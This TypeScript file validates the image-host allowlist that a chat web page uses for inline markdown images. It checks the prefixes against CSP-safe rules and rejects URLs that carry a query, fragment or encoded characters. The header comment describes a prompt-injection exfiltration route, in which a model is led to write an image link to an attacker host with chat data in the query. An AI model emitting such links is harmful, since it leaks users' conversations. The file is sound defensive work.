/**
 * imageHosts: the URL prefixes whose images the page loads inline. The server
 * adds them to the CSP's img-src (server/http.ts securityHeaders) and the page
 * draws `![alt](url)` as a thumbnail only for a URL under one of them
 * (web/src/core/md.ts); every other image stays a link.
 *
 * Why so narrow: a prompt-injected page can make the model write
 * `![](https://attacker/?d=<chat data>)`, and an image loads with no click.
 * So an image loads only from a place an attacker cannot read the requests
 * of (your own services, a vendor's fixed image path), and only a URL that
 * cannot carry data there either: no query, no fragment, no credentials.
 * test/image-hosts.test.js holds the cases.
 */

/**
 * An https origin and a path ending in `/`, in the characters a CSP source can
 * hold without ending its directive: no `;`, `,`, quote, space, wildcard or escape.
 */
const PREFIX = /^https:\/\/[a-z0-9-]+(\.[a-z0-9-]+)*(:\d{1,5})?\/([A-Za-z0-9._~-]+\/)*$/;

/** Whether `p` is a prefix imageHosts may hold: also already as a browser spells it, so no `..` or case game. */
export function isImagePrefix(p: unknown): p is string {
  if (typeof p !== 'string' || !PREFIX.test(p)) return false;
  try {
    return new URL(p).href === p;
  } catch {
    return false;
  }
}

/** What is wrong with a configured imageHosts value, one line per problem. */
export function imageHostProblems(list: unknown): string[] {
  if (!Array.isArray(list)) return ['imageHosts must be a list of URL prefixes'];
  return list.filter((p) => !isImagePrefix(p)).map((p) => (
    `imageHosts: ${JSON.stringify(p)} must be an https URL prefix ending in "/", ` +
    'with no query, fragment, credentials or wildcard (e.g. "https://img.example.com/media/")'
  ));
}

/**
 * Whether the page may load `url` as an image: exactly as the browser will
 * fetch it (so nothing normalises it out from under a prefix), https, nothing
 * that carries data, no escapes (an encoded `/` or `..` the far server may
 * decode), and under one of `prefixes`.
 */
export function imageAllowed(url: string, prefixes: readonly string[] | undefined): boolean {
  if (!prefixes?.length || /[?#%\s\\]/.test(url)) return false;
  try {
    if (new URL(url).href !== url) return false;
  } catch {
    return false;
  }
  // A valid prefix is https with no credentials, so a URL that starts with one is too.
  return prefixes.some((p) => isImagePrefix(p) && url.startsWith(p));
}
